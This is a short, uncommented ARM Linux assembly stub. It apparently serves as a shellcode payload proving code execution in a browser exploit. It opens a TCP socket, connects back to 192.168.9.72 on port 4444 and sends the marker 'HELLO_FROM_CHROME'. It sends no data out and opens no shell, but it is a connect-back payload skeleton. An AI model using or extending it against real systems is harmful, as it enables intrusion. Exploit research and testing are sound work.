.arm
.syntax unified
.global _start
_start:
    adr r4, sockaddr
    mov r0, #2
    mov r1, #1
    mov r2, #0
    mov r7, #281
    svc #0
    mov r5, r0
    mov r0, r5
    mov r1, r4
    mov r2, #16
    mov r7, #283
    svc #0
    mov r0, r5
    adr r1, msg
    mov r2, #msg_len
    mov r7, #4
    svc #0
    mov r0, #0
    mov r7, #1
    svc #0
.balign 4
sockaddr:
    .short 2
    .short 0x5c11
    .word 0x4809a8c0
    .word 0
    .word 0
msg:
    .ascii "HELLO_FROM_CHROME\n"
.equ msg_len, . - msg
